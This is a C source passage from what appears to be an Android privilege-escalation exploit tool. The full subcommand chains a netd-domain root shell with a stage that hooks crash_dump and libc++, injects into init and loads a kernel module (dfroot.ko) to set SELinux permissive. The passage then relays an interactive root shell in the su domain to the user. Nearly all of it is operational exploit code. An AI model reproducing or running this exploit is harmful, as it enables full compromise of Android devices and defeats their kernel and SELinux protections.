    }
    fprintf(stderr, "[+] stage 1 done. SELinux should be permissive now.\n");
    return 0;
}

static int cmd_stage1(void) {
    if (sysconf(_SC_PAGESIZE) != 4096) {
        fprintf(stderr, "[-] full chain currently requires 4K kernel pages\n");
        return 1;
    }
    return run_stage1();
}

static int cmd_full(int argc, char **argv) {
    (void)argc; (void)argv;
    if (sysconf(_SC_PAGESIZE) != 4096) {
        fprintf(stderr, "[-] full chain currently requires 4K kernel pages\n");
        return 1;
    }
    int stage0_shell = 0;
    if (getuid() == 0) {
        fprintf(stderr, "[*] already uid 0; skipping stage 0 netd shell\n");
    } else {
        /* stage 0: netd domain root shell via DirtyWrap -> iptables -> netd re-exec */
        if (cmd_setup() != 0) { fprintf(stderr, "[-] stage 0 (netd shell) failed\n"); return 1; }
        stage0_shell = 1;
    }
    /* stage 1: DWRoot chain in shell domain: crash_dump bridge -> libc++ hook
       -> init tid=1 -> vendor_modprobe insmod dfroot.ko -> SELinux permissive */
    if (run_stage1() != 0) return 1;
    if (!stage0_shell) {
        fprintf(stderr, "[+] full chain complete; current uid 0 shell is now unrestricted\n");
        return 0;
    }
    /* Now the netd-domain root shell (45678) is a full root shell (uid 0, permissive).
       Connect and hand the terminal over: send exec sh -i so a '#' prompt appears,
       then relay stdin/stdout until the user exits (Ctrl-D / exit). */
    int s = connect_payload('S', 3000);
    if (s < 0) {
        fprintf(stderr, "[-] cannot connect to 127.0.0.1:%d\n", DEADMAN_PORT);
        fprintf(stderr, "[*] verify via: %s shell \"getenforce; id\"\n", argv[0]);
        return 1;
    }
    fprintf(stderr, "[+] dropping into root shell (uid=0, groups=0(root), u:r:su:s0, permissive). Type 'exit' to leave.\n");
    fprintf(stderr, "[!] note: the su domain only works while SELinux is permissive; do NOT run 'setenforce 1' inside this shell (it kills the shell). Reboot to restore Enforcing.\n");
    /* Try to switch the root shell's SELinux domain from netd to the standard root
       domain 'su' (works because SELinux is permissive now: writing /proc/self/attr/exec
       and exec'ing a real binary applies the requested context). */
    const char *boot =
        "echo -n u:r:su:s0 > /proc/self/attr/exec 2>/dev/null; "
        "exec /system/bin/sh -i\n";
    if (send_full(s, boot, strlen(boot)) != 0) { close(s); return 1; }
    usleep(200 * 1000);
    /* drain any banner/prompt already produced */
    {
        char b0[4096];
        ssize_t n0;
        fcntl(s, F_SETFL, fcntl(s, F_GETFL, 0) | O_NONBLOCK);
        while ((n0 = recv(s, b0, sizeof(b0), 0)) > 0) fwrite(b0, 1, n0, stdout);
        fcntl(s, F_SETFL, fcntl(s, F_GETFL, 0) & ~O_NONBLOCK);
    }
    fflush(stdout);
    int in = 0;
    fd_set rfds; int maxfd = s > in ? s : in;
    char b[4096];
    for (;;) {
        FD_ZERO(&rfds); FD_SET(in, &rfds); FD_SET(s, &rfds);
        int r = select(maxfd + 1, &rfds, NULL, NULL, NULL);
        if (r < 0 && errno == EINTR) continue;
        if (r <= 0) break;
        if (FD_ISSET(in, &rfds)) {
            ssize_t n = read(in, b, sizeof(b));
            if (n <= 0) { shutdown(s, SHUT_WR); break; }
            if (send_full(s, b, (size_t)n) != 0) break;
        }
        if (FD_ISSET(s, &rfds)) {
            ssize_t n = recv(s, b, sizeof(b), 0);
            if (n <= 0) break;
            fwrite(b, 1, n, stdout); fflush(stdout);
        }
    }
    ssize_t n; while ((n = recv(s, b, sizeof(b), 0)) > 0) fwrite(b, 1, n, stdout);
    close(s);
    return 0;
}

static int dw_main(int argc, char **argv) {
    if (argc < 2) { fprintf(stderr, "usage: %s setup | shell [cmd...] | restore | stage1 | full\n", argv[0]); return 2; }
    if (!strcmp(argv[1], "setup") || !strcmp(argv[1], "restore") || !strcmp(argv[1], "stage1") || !strcmp(argv[1], "full")) {
        mkdir(DW_STAGE_DIR, 0700);
        chmod(DW_STAGE_DIR, 0700);
        int lockfd = open(LOCK_PATH, O_RDWR | O_CREAT | O_NOFOLLOW | O_CLOEXEC, 0600);
        if (lockfd < 0 || flock(lockfd, LOCK_EX | LOCK_NB) != 0) {
            fprintf(stderr, "[-] another setup/full/restore instance is active\n");
            if (lockfd >= 0) close(lockfd);
            return 1;
        }
        int rc;
        if (!strcmp(argv[1], "setup")) rc = cmd_setup();
        else if (!strcmp(argv[1], "restore")) rc = cmd_restore();
        else if (!strcmp(argv[1], "stage1")) rc = cmd_stage1();
        else rc = cmd_full(argc, argv);
        close(lockfd);
        return rc;
    }
    if (!strcmp(argv[1], "shell")) return cmd_shell(argc, argv);
    fprintf(stderr, "unknown subcommand\n"); return 2;
}

int main(int argc, char **argv) {
    dw_log_init(argc, argv);
    int rc = dw_main(argc, argv);
    dw_log_close(rc);
    return rc;
}
